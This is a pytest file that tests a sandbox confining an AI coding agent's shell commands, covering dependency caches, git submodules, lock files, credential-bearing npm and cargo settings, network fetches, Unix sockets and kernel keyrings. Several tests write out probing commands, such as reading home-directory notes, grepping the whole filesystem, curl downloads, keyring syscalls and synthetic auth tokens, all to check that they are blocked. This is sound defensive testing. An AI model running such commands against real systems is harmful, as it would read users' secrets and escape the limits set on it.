    (ctx.root / "zz" / "Cargo.lock").write_text(CRATE.format(name="theirs", sum=sums["theirs"]))
    (ctx.root / "go.sum").write_text("example.org/Team/theirs v1.0.0 h1:theirs\n")
    look = "grep -rh SOURCE $HOME/.cargo $HOME/go $HOME/.pub-cache $CARGO_HOME ${GOPROXY:7:-4}"
    assert {*boxed(ctx, f"{look} 2>/dev/null").splitlines()} == {"SOURCE ours"}
    for name in ("crate", "lib.rs", "zip", "lib.dart"):
        assert boxed(ctx, f"find / -name '*{name}' -path '*ours*' 2>/dev/null"), name
    assert boxed(ctx, "ls -d $HOME/.cargo $HOME/go $HOME/.pub-cache", network=True).count("No such")
    assert "SOURCE" not in boxed(ctx, "grep -rh SOURCE / --include='*ours*' -s", network=True)
    assert not ctx.policy.box.job.read_outside


@needs_bwrap
def test_a_dependency_from_git_is_its_commit_and_nothing_else(
    make: Make, home: Path, tmp_path: Path
) -> None:
    ctx, dep = make(), make_repo(tmp_path / "dep")
    git = partial(subprocess.run, cwd=dep, check=True, capture_output=True, text=True)
    first = git(["git", "rev-parse", "HEAD"]).stdout.strip()
    (dep / "later.txt").write_text("LATER\n")
    git(["git", "add", "-A"])
    git(["git", "commit", "-qm", "later work"])
    db, trees = home / ".cargo/git/db/dep-1a", home / ".cargo/git/checkouts/dep-1a"
    trees.mkdir(parents=True)
    git(["git", "clone", "-q", "--bare", str(dep), str(db)])
    git(["git", "clone", "-q", str(dep), str(trees / first[:7])])
    git(["git", "-C", str(trees / first[:7]), "checkout", "-q", first])
    (db / "FETCH_HEAD").write_text(f"{first}\t\t'HEAD' of https://example.org/team/dep\n")
    assert ctx.policy.box is not None
    seen = (
        "cat $CARGO_HOME/git/checkouts/*/*/calc.py; for d in $CARGO_HOME/git/db/* "
        "$CARGO_HOME/git/checkouts/*/*/.git; do git --git-dir=$d log --all --format=%H; "
        f"git --git-dir=$d show {first}:calc.py | head -1; done; cat $HOME/.cargo/git/db/*/*"
    )
    lock = '[[package]]\nname = "dep"\nversion = "1.0.0"\nsource = "git+https://{}?rev=1#{}"\n'
    for url, rev, there in (
        ("example.org/other/dep.git", first, False),
        ("example.org/team/dep.git", "0" * 40, False),
        ("user:synthetic@example.org/team/dep.git", first, True),
    ):
        commit(ctx.policy.box, ctx.root, Cargo_lock=lock.format(url, rev))
        said = boxed(ctx, seen)
        assert (said.count("def add") == 3) is there and (said.count(first) >= 1) is there, said
        assert "LATER" not in said and "later" not in said


@needs_bwrap
def test_the_repository_of_a_submodule_is_covered(make: Make, home: Path, tmp_path: Path) -> None:
    ctx, sub, dep = make(), make_repo(tmp_path / "sub"), make_repo(tmp_path / "dep")
    git = partial(subprocess.run, check=True, capture_output=True, text=True)
    (sub / "calc.py").write_text("now = 1\n")
    git(["git", "commit", "-qam", "second"], cwd=sub)
    head = git(["git", "rev-parse", "HEAD"], cwd=dep).stdout.strip()
    db, cargo = home / ".cargo/git/db/dep-1a", home / ".cargo/git/checkouts/dep-1a" / head[:7]
    pub = home / f".pub-cache/git/dep-{head}"
    git(["git", "clone", "-q", "--bare", str(dep), str(db)])
    (db / "FETCH_HEAD").write_text(f"{head}\t\t'HEAD' of https://example.org/dep\n")
    for tree in (cargo, pub):
        git(["git", "clone", "-q", str(dep), str(tree)])
        git(["git", "config", "remote.origin.url", "https://example.org/dep"], cwd=tree)
        git(["git", "clone", "-q", str(sub), str(tree / "deep" / "vendored")])
        put(tree / "other" / ".git", "gitdir: ELSEWHERE\n")
    assert ctx.policy.box is not None
    commit(
        ctx.policy.box,
        ctx.root,
        Cargo_lock='[[package]]\nname = "dep"\nversion = "1.0.0"\n'
        f'source = "git+https://example.org/dep#{head}"\n',
        pubspec_lock=f"packages:\n  dep:\n    description:\n      resolved-ref: {head}\n"
        "      url: https://example.org/dep\n    source: git\n    version: '1'\n",
    )
    for tree in (
        f"$HOME/.cargo/git/checkouts/dep-1a/{head[:7]}",
        f"$HOME/.pub-cache/git/dep-{head}",
    ):
        said = boxed(
            ctx,
            f"cd {tree}; cat deep/vendored/calc.py other/.git; ls -A deep/vendored/.git; "
            "git --git-dir=deep/vendored/.git log --all -p",
        )
        assert "now = 1" in said and "not a git repository" in said, said
        assert "def add" not in said and "ELSEWHERE" not in said and "HEAD" not in said, said


def test_a_package_that_cannot_be_looked_through_is_not_shown(tmp_path: Path) -> None:
    for name in ("plain", "link", "shut"):
        put(tmp_path / name / "sub" / "a.txt", "a")
    (tmp_path / "link" / "sub" / ".git").symlink_to(tmp_path / "plain")
    (tmp_path / "shut" / "sub").chmod(0)
    try:
        shown = [len(packages._tree(tmp_path / n, tmp_path)) for n in ("plain", "link", "shut")]
    finally:
        (tmp_path / "shut" / "sub").chmod(0o755)
    assert shown == ([1, 0, 0] if os.getuid() else [1, 0, 1])


def test_a_lock_file_that_is_no_lock_names_nothing(tmp_path: Path) -> None:
    root, row = make_repo(tmp_path / "p"), "    source: hosted\n    version: '1.0.0'\n"
    fine = "packages:\n  ours:\n    description: {name: ours, sha256: ab}\n" + row
    for content, there in (
        (fine, 1),
        (fine + "x: &a [1]\ny: *a\n", 0),
        ("a: &a {k: 1}\nb:\n  <<: [*a, *a]\n" + fine, 0),
        (fine + "#" * 1_000_000, 0),
        ("packages: " + "[" * 100_000, 0),
    ):
        (root / "pubspec.lock").write_text(content)
        subprocess.run(["git", "add", "-A"], cwd=root, check=True)
        subprocess.run(["git", "commit", "-qm", "lock"], cwd=root, check=True)
        assert len(packages.named(root, ct._commit(root)).pub) == there, content[:60]


def test_the_lock_files_are_read_up_to_a_total(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = make_repo(tmp_path / "p")
    for name in ("a", "b"):
        put(root / name / "Cargo.lock", CRATE.format(name=name, sum="1"))
    subprocess.run(["git", "add", "-A"], cwd=root, check=True)
    subprocess.run(["git", "commit", "-qm", "locks"], cwd=root, check=True)
    assert len(packages.named(root, ct._commit(root)).crates) == 2
    monkeypatch.setattr(packages, "_MAX_TOTAL", 200)
    assert [*packages.named(root, ct._commit(root)).crates] == [("a", "1.0.0")]


@needs_bwrap
def test_the_result_says_how_many_packages_are_left_out(
    make: Make, home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(packages, "MOST", 2)
    ctx = make()
    assert ctx.policy.box is not None
    crates = {n: put(home / f".cargo/registry/cache/r/{n}-1.0.0.crate", n) for n in "abcde"}
    lock = "".join(CRATE.format(name=n, sum=s) for n, s in crates.items())
    commit(ctx.policy.box, ctx.root, Cargo_lock=lock)
    for _ in range(2):  # the second one finds what the first one made
        r = run(ctx, "ls $CARGO_HOME/registry/cache/r")
        assert "b-1.0.0" in r.text and "c-1.0.0" not in r.text
        assert "[3 packages of the lock files are not there" in r.text, r.text


@needs_bwrap
def test_pub_looks_where_the_packages_of_the_lock_are(make: Make, home: Path) -> None:
    ctx = make()
    box = ctx.policy.box
    assert box is not None
    mine, setup = home / ".pub-cache", setup_run.cache_dir().resolve() / "pub"
    put(setup / "hosted/pub.dev/other-1.0.0/lib.dart", "other")
    put(mine / "hosted/pub.dev/ours-1.0.0/lib.dart", "SOURCE ours\n")
    put(mine / "hosted-hashes/pub.dev/ours-1.0.0.sha256", "ab")
    row = (
        "    dependency: transitive\n    description:\n      name: {0}\n      sha256: ab\n"
        '    source: hosted\n    version: "1.0.0"\n'
    )
    look = "cat $PUB_CACHE/hosted/pub.dev/*/lib.dart; echo $PUB_CACHE"
    assert str(setup) in boxed(ctx, look)
    commit(box, ctx.root, pubspec_lock="packages:\n  ours:\n" + row.format("ours"))
    assert boxed(ctx, look).split() == ["SOURCE", "ours", str(mine)]
    # What a command of the run fetched is in a cache of its own.
    assert boxed(ctx, "echo $PUB_CACHE", network=True).strip() != str(mine)
    put(box.cache / "pub/hosted/pub.dev/ours-1.0.0/lib.dart", "fetched\n")
    assert boxed(ctx, look).split() == ["fetched", str(box.cache / "pub")]


SETTINGS_FILES = {
    ".cargo/config.toml": '[build]\nrustflags = ["-Dwarnings"]\n[registries.my]\n'
    'index = "ssh://git@example.org/index"\n',
    "web/.npmrc": "save-exact=true\nalways-auth=true\nregistry=https://example.org/npm/\n",
}


@needs_bwrap
def test_settings_of_cargo_and_npm_that_are_committed_can_be_read(make: Make, home: Path) -> None:
    ctx = make()
    box = ctx.policy.box
    assert box is not None
    for name, content in SETTINGS_FILES.items():
        put(ctx.root / name, content)
        put(home / name.removeprefix("web/"), "SYNTHETIC\n")
    commit(box, ctx.root)
    r = run(ctx, "for f in .cargo/config.toml web/.npmrc; do cat $f; done; git show")
    assert r.text.count("rustflags") == 2 and r.text.count("save-exact") == 2, r.text
    assert "no command can read" not in r.text
    assert "SYNTHETIC" not in boxed(ctx, "cat $HOME/.cargo/config.toml $HOME/.npmrc")
    # One that git does not have, as a person may keep it.
    put(ctx.root / "x" / ".npmrc", "save-exact=true\n")
    r = run(ctx, "for f in x/.npmrc; do cat $f; done")
    assert "save-exact" not in r.text and "[no command can read x/.npmrc: " in r.text


def test_a_long_line_in_such_a_file_costs_no_time() -> None:
    began = time.monotonic()
    for part in ("a", "a:", "//:_", "://a", " ", "\n", "://", "token"):
        assert not ct._CREDENTIAL.search("x" + part * (100_000 // len(part)) + "x"), part
    assert time.monotonic() - began < 5


CREDENTIALS = (  # in two parts: a result names at most five files
    {
        ".cargo/config.toml": '[registries.my]\ntoken = "synthetic"',
        ".cargo/config": '[http]\nproxy = "someone:synthetic@example.org:80"',
        ".npmrc": "//example.org/:_authToken=synthetic",
        "web/.npmrc": "//example.org/:_password=synthetic",
    },
    {
        ".cargo/config.toml": '[registry]\ncredential-provider = "cargo:token"',
        "web/.cargo/config.toml": '[env]\nMY_API_KEY = "synthetic"',
        ".npmrc": "_auth=synthetic",
        "web/.npmrc": "registry=https://synthetic@example.org/",
    },
)


@needs_bwrap
@pytest.mark.parametrize("files", CREDENTIALS)
def test_settings_with_a_credential_stay_closed(make: Make, files: dict[str, str]) -> None:
    """In the file, in the commit or only in what is staged: none of them is shown."""
    ctx = make()
    box = ctx.policy.box
    assert box is not None
    look = f"for f in {' '.join(files)}; do cat $f; git show HEAD:$f; git show :$f; done; true"

    def write(secret: bool) -> None:
        for name, line in files.items():
            put(ctx.root / name, line if secret else "# plain\n")

    for committed, staged, now in (
        (True, True, True),
        (True, False, False),
        (False, True, False),
        (False, False, True),
    ):
        write(committed)
        commit(box, ctx.root)
        write(staged)
        subprocess.run(["git", "add", "-A"], cwd=ctx.root, check=True)
        write(now)
        r = run(ctx, look)
        assert "synthetic" not in r.text and "cargo:token" not in r.text, r.text
        (said,) = [ln for ln in r.text.splitlines() if ln.startswith("[no command can read ")]
        named = said.removeprefix("[no command can read ").partition(": ")[0]
        assert set(named.split(", ")) == set(files), said


@needs_bwrap
def test_a_link_as_a_lock_file_is_not_followed(make: Make) -> None:
    ctx = make()
    run(ctx, "for f in Cargo.lock pubspec.lock go.sum; do ln -s /dev/zero $f; done")
    assert "calc.py" in run(ctx, "ls").text


@needs_bwrap
def test_a_fetch_does_not_see_who_committed(make: Make) -> None:
    ctx = make()
    assert ctx.policy.box is not None
    look = f"cat {ctx.policy.box.notes}/git-*/.git/HEAD"
    assert "ref: " in boxed(ctx, look)
    assert "No such file" in boxed(ctx, look, network=True)


@needs_bwrap
def test_a_tracked_secret_is_closed_in_a_folder_of_a_build_too(make: Make) -> None:
    ctx = make(rules={"write": "conf/venv/kept.txt"})
    for name in ("deploy/target/prod.env", "conf/venv/kept.txt", "a/node_modules/x/b.pem"):
        put(ctx.root / name, "SYNTHETIC\n")
    (ctx.root / ".gitignore").write_text("target/\nvenv/\nnode_modules/\n")
    subprocess.run(["git", "add", "-f", "deploy", "conf", ".gitignore"], cwd=ctx.root, check=True)
    r = run(ctx, "for f in deploy/target/prod.env; do cat $f; echo x > conf/venv/kept.txt; done")
    assert "SYNTHETIC" not in r.text and "Read-only" in r.text
    # Ignored, and git has no file there: what an installer left.
    assert "SYNTHETIC" in run(ctx, "for f in a/node_modules/x/b.pem; do cat $f; done").text


@needs_bwrap
def test_git_has_no_copy_of_large_files(make: Make, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(ct, "_MAX_BLOB", 1000)
    ctx = make()
    (ctx.root / "big.bin").write_text("x" * 2000)
    subprocess.run(["git", "add", "-A"], cwd=ctx.root, check=True)
    subprocess.run(["git", "commit", "-qm", "big"], cwd=ctx.root, check=True)
    (ctx.root / "calc.py").write_text("new\n")
    r = run(ctx, "git status --short")
    assert r.text.startswith("M calc.py") and "big.bin]" in r.text, r.text
    assert "big.bin" not in run(ctx, "cat calc.py").text


@needs_bwrap
def test_git_that_could_not_be_copied_is_not_tried_again(
    make: Make, monkeypatch: pytest.MonkeyPatch
) -> None:
    box, calls = make().policy.box, list[str]()
    assert box is not None

    def slow(self: ct.Box, git: Path, head: str) -> Path:
        calls.append(head)
        raise subprocess.TimeoutExpired("git", 120)

    monkeypatch.setattr(ct.Box, "_small_repository", slow)
    assert box._snapshot() is None and box.at(box.policy)._snapshot() is None
    assert len(calls) == 1


@needs_bwrap
def test_too_many_closed_files_are_told_by_who_made_them(make: Make) -> None:
    ctx = make()
    run(ctx, "for i in $(seq 3000); do echo > $i.env; done")
    with pytest.raises(OSError, match="commands of this run made 3000 files"):
        run(ctx, "ls")


@needs_bwrap
def test_a_closed_folder_is_one_mount(make: Make) -> None:
    """A code generator may write thousands of files. A rule that names their folder closes it as a
    whole, new files too; a secret in it stays closed to a read."""
    ctx = make(rules={"write": "client/out"})
    out = ctx.root / "client/out"
    (out / "sub").mkdir(parents=True)
    for n in range(5000):
        (out / f"m{n}.txt").write_text(f"{n}\n")
    (out / "sub/a.env").write_text("KEY=synthetic\n")
    text = run(
        ctx,
        "for f in client/out; do echo x > $f/m0.txt; echo x > $f/sub/new.txt; mv $f gone; "
        "mv client gone; cat $f/m4999.txt; cat $f/sub/a.env; echo x > client/beside.txt; done",
    ).text
    assert "4999\n" in text and "synthetic" not in text and not ctx.broken_rules
    assert (out / "m0.txt").read_text() == "0\n" and len(list(out.iterdir())) == 5001
    assert (ctx.root / "client/beside.txt").exists() and not (out / "sub/new.txt").exists()


ABSTRACT = """import socket
s = socket.socket(socket.AF_UNIX)
s.connect(chr(0) + NAME)
print("connected")
"""
PAIRS = """import socket
a, b = socket.socketpair()
a.send(b"pair"); print(b.recv(9).decode())
try:
    socket.socketpair(socket.AF_UNIX, socket.SOCK_DGRAM); print("dgram")
except OSError: print("no dgram")
"""


@needs_bwrap
def test_a_line_that_fetches_reaches_no_unix_socket(make: Make) -> None:
    ctx, name = make(), f"llm-gate-test-{os.getpid()}"
    (ctx.root / "a.py").write_text(ABSTRACT.replace("NAME", repr(name)))
    (ctx.root / "p.py").write_text(PAIRS)
    box = ctx.policy.box
    assert box is not None
    with socket.socket(socket.AF_UNIX) as s:
        s.bind("\0" + name)
        s.listen()
        with box.started(ct.Plan("python3 a.py; python3 p.py", network=True)) as (argv, env):
            r = subprocess.run(argv, env=env, capture_output=True, text=True, check=False)
    assert "connected" not in r.stdout and "not supported" in r.stderr
    assert r.stdout.split("\n")[:2] == ["pair", "no dgram"]


KEYS = """import ctypes
libc = ctypes.CDLL(None, use_errno=True)
for call in NUMBERS:
    print(libc.syscall(call, 0, -3, 0, 0, 0), ctypes.get_errno())
try:
    print(open("/proc/keys").read())
except OSError:
    print("closed")
"""


@needs_bwrap
@pytest.mark.parametrize("level", ["contained", "open"])
def test_the_keys_of_the_kernel_are_out_of_reach(make: Make, level: str) -> None:
    ctx = make(level)
    numbers = boxstart.MACHINES[os.uname().machine][0][1]
    (ctx.root / "k.py").write_text(KEYS.replace("NUMBERS", repr(numbers)))
    r = run(ctx, "for i in 1; do python3 k.py; done")
    assert r.text.startswith("-1 1\n-1 1\n-1 1\nclosed\n"), r.text


# -- fetched files ------------------------------------------------------------------------------


@needs_bwrap
@pytest.mark.parametrize("level", ["contained", "open"])
def test_every_command_with_the_network_marks_the_job(make: Make, web: str, level: str) -> None:
    ctx = make(level)
    box = ctx.policy.box
    assert box is not None and not box.job.fetched
    get = f"import urllib.request as u; open('x.py','wb').write(u.urlopen('{web}').read())"
    run(ctx, f'python3 -c "{get}"' if level == "open" else f"curl -s -o x.py {web}")
    assert box.job.fetched and ctx.policy.for_run(ctx.root).box is not None


@needs_bwrap
@pytest.mark.parametrize("level", ["contained", "open"])
def test_a_job_that_read_outside_stays_local(tmp_path: Path, home: Path, level: str) -> None:
    repo = make_repo(tmp_path / "proj")
    look = tools(("bash", {"command": f"for f in {home}/notes/plan.txt; do cat $f; done"}))
    l2 = FakeSup([_l2_fix])
    with FakeModel(by_model(gate_code_fast=[look, text("no"), text("no")], gate_code=[])) as fake:
        c = cascade(fake, repo, tmp_path, sups={"2": [l2], "3": [l2]})
        c.worker.commands = level
        res = c.run("fix add").data
    assert not l2.calls and res["status"] == "failed"
    assert res["privacy"]["read_outside"] and not res["privacy"]["cloud_allowed"]
    assert res["chain_end"]["cut"] == {"kind": "privacy", "why": ct.LOCAL_FROM_NOW}
    assert res["notices"].count(ct.LOCAL_FROM_NOW) == 1
    assert any("open —" in n for n in res["notices"]) == (level == "open")


@needs_bwrap
def test_a_job_that_stayed_inside_may_still_climb(tmp_path: Path) -> None:
    repo = make_repo(tmp_path / "proj")
    look = tools(("bash", {"command": "for f in *.py; do cat $f; done"}))
    l2 = FakeSup([_l2_fix])
    with FakeModel(by_model(gate_code_fast=[look, text("no"), text("no")], gate_code=[])) as fake:
        c = cascade(fake, repo, tmp_path, sups={"2": [l2], "3": [l2]})
        c.worker.commands = "contained"
        res = c.run("fix add").data
    assert l2.calls and res["status"] == "ok" and not res["privacy"]["read_outside"]


@needs_bwrap
def test_the_result_says_that_files_were_fetched(tmp_path: Path, web: str) -> None:
    repo = make_repo(tmp_path / "proj")
    get = tools(("bash", {"command": f"curl -s -o x.txt {web}"}))
    for asks, fetched in ((get, True), (text("no"), False)):
        with FakeModel(
            by_model(gate_code_fast=[asks, tools(FIX), text("done")], gate_code=[])
        ) as fake:
            c = cascade(fake, repo, tmp_path)
            c.worker.commands = "contained"
            res = c.run("fix add").data
        assert res["fetched"] is fetched and (ct.FETCHED in res["notices"]) is fetched


# -- who switches it on ------------------------------------------------------------------------


def level_in(tmp_path: Path, repo: Path, **worker: Any) -> str:
    """The level of a cascade there: that of the policy its workers get."""
    s = settings_for("http://127.0.0.1:9")
    s.raw = {**s.raw, "cascade": {**(s.raw.get("cascade") or {}), "worker": worker}}
    policy = Policy.load(repo, BASE, Path("/nonexistent"), returns_diff=True)
    ct.attach(policy, s, repo, "", WebJob())
    return policy.box.level if policy.box else "rules"


def test_the_package_switches_nothing_on() -> None:
    assert agent_config()["cascade"]["worker"]["commands"] == "auto"
    assert ct.configured({}) == "auto"
    assert parser().parse_args([]).commands == ""


@needs_bwrap
def test_only_a_project_made_here_is_trusted(tmp_path: Path, home: Path) -> None:
    repo = make_repo(tmp_path / "mine")
    assert level_in(tmp_path, repo) == "rules"
    ct.remember(repo, by="llm-gate new")
    assert level_in(tmp_path, repo) == "contained"
    assert str(repo) not in (repo / ".git" / "llm-gate" / "machine").read_text()
    clone = tmp_path / "clone"
    subprocess.run(["git", "clone", "-q", str(repo), str(clone)], check=True)
    assert level_in(tmp_path, clone) == "rules"
    # Another repository at the same place is not the one that was trusted.
    repo.rename(tmp_path / "old")
    make_repo(repo)
    assert level_in(tmp_path, repo) == "rules"


@needs_bwrap
def test_a_repository_cannot_switch_it_on(tmp_path: Path, home: Path) -> None:
    repo = make_repo(tmp_path / "foreign")
    faked = {"cascade": {"worker": {"commands": "open"}}, "commands": "open"}
    for name in ("agent.yaml", "permissions.yaml", "config.yaml", "project.yaml"):
        (repo / ".llm-gate" / name).write_text(json.dumps(faked))
    (repo / ".git" / "llm-gate").mkdir()
    (repo / ".git" / "llm-gate" / "machine").write_text("0" * 32)
    (repo / ".git" / "llm-gate" / "trusted-projects.json").write_text(
        json.dumps({str(repo): {"mark": "0" * 32, "commands": "contained"}})
    )
    with FakeModel(by_model(gate_code_fast=[tools(FIX), text("Fixed.")])) as fake:
        s = settings_for(fake.url)
        c = cascade(fake, repo, tmp_path)
        c.settings = s
        res = c.run("fix add").data
    # Nothing about a box; the keys in its rules file are named as meaning nothing.
    assert res["status"] == "ok" and all("is not known and has no effect" in n for n in c.said)
    assert level_in(tmp_path, repo) == "rules"


@needs_bwrap
def test_the_word_of_the_person(
    tmp_path: Path, home: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    repo = make_repo(tmp_path / "proj")
    assert level_in(tmp_path, repo, commands="open") == "open"
    assert code_main(["commands", "contained", "-C", str(repo)]) == 0
    assert level_in(tmp_path, repo) == "contained"
    assert code_main(["commands", "rules", "-C", str(repo)]) == 0
    assert "rules" in capsys.readouterr().out
    assert level_in(tmp_path, repo, commands="open") == "rules"
    with pytest.raises(SystemExit):  # `open` is not kept for a project
        code_main(["commands", "open", "-C", str(repo)])
    with pytest.raises(ValueError, match="is 'all'"):
        ct.configured({"worker": {"commands": "all"}})


def test_on_a_mac_only_the_word_of_a_person_switches_it_on(
    tmp_path: Path, home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = make_repo(tmp_path / "proj")
    ct.remember(repo, by="llm-gate new")
    assert ct.level_of(repo, "auto") == "contained"
    monkeypatch.setattr("sys.platform", "darwin")
    assert ct.level_of(repo, "auto") == "rules" and ct.level_of(repo, "open") == "open"
    ct.remember(repo, by=ct.BY_OWNER)
    assert ct.level_of(repo, "auto") == "contained"
    monkeypatch.setattr(ct, "problem", lambda *_a: "")
    monkeypatch.setattr(setup_run, "sandbox_backend", lambda: "sandbox-exec")
    policy = Policy.load(repo, BASE, Path("/nonexistent"), returns_diff=True)
    said = ct.attach(policy, settings_for("http://127.0.0.1:9"), repo, "contained", WebJob())
    assert "never tried on a Mac" in said and policy.box is not None
    (repo / "keep").mkdir()
    (repo / "keep" / "a.txt").write_text("x")
    policy.forbid("write", "keep/a.txt")
    with policy.box.started(ct.Plan("true")) as (argv, _):
        given = {argv[n + 1] for n, a in enumerate(argv) if a == "-D"}
    values = {v.partition("=")[2] for v in given if v.startswith("HIDDEN_")}
    assert {str(p) for p in ct._private_places()} <= values
    assert [v for v in given if v.startswith("FIXED_") and v.endswith("/keep")]


def test_the_profile_of_a_mac_hides_before_it_shows() -> None:
    """The last rule that matches wins: the worktree lies in the state, which is hidden."""
    text = setup_macos.profile(0, 0, network=False, n_hidden=1, n_fixed=1)
    hidden = text.index('(deny file-read* (subpath (param "HIDDEN_0")))')
    assert hidden < text.index('(allow file-read* (subpath (param "PROJECT"))')
    assert '(deny file-write-unlink (literal (param "FIXED_0")))' in text


def test_without_a_sandbox_the_rules_hold(
    tmp_path: Path, home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = make_repo(tmp_path / "proj")
    monkeypatch.setattr(ct.setup_run, "sandbox_backend", lambda: "")
    look = tools(("bash", {"command": "for f in *; do echo $f; done"}))
    with FakeModel(by_model(gate_code_fast=[look, tools(FIX), text("Fixed.")])) as fake:
        c = cascade(fake, repo, tmp_path)
        c.worker.commands = "contained"
        res = c.run("fix add").data
    assert len([n for n in res["notices"] if "is not possible" in n]) == 1
    assert res["refused"] and res["status"] == "ok"


@needs_bwrap
def test_the_worker_of_an_mcp_client_reads_nothing_outside(tmp_path: Path, home: Path) -> None:
    repo = make_repo(tmp_path / "proj")
    policy = Policy.load(repo, BASE, Path("/nonexistent"), returns_diff=True)
    said = ct.attach(policy, settings_for("http://127.0.0.1:9"), repo, "open", WebJob(mcp=True))
    assert policy.box is not None and policy.box.level == "contained" and "MCP" in said
    d, plan = policy.box.look(f"for f in {home}/notes/*; do cat $f; done")
    assert d.allowed and plan is not None and not plan.views and not plan.outside
    assert not policy.box.look("npm ci")[0].allowed


def test_the_places_that_a_command_names(tmp_path: Path, home: Path) -> None:
    root = tmp_path / "wt"
    root.mkdir()
    notes = home / "notes"
    for command in ("cat ~/notes/plan.txt", 'cat "$HOME/notes/plan.txt"', f"cat {notes}/plan.txt"):
        assert ct.named_paths(command, root) == [notes / "plan.txt"], command
    assert ct.named_paths("ls ~/notes/*.txt", root) == [notes]
    assert ct.named_paths("ls ../home/notes", root) == [notes]
    for command in ("ls src /usr/bin /tmp/x", "curl https://example.org/etc", "ls /", "echo a/b"):
        assert ct.named_paths(command, root) == [], command
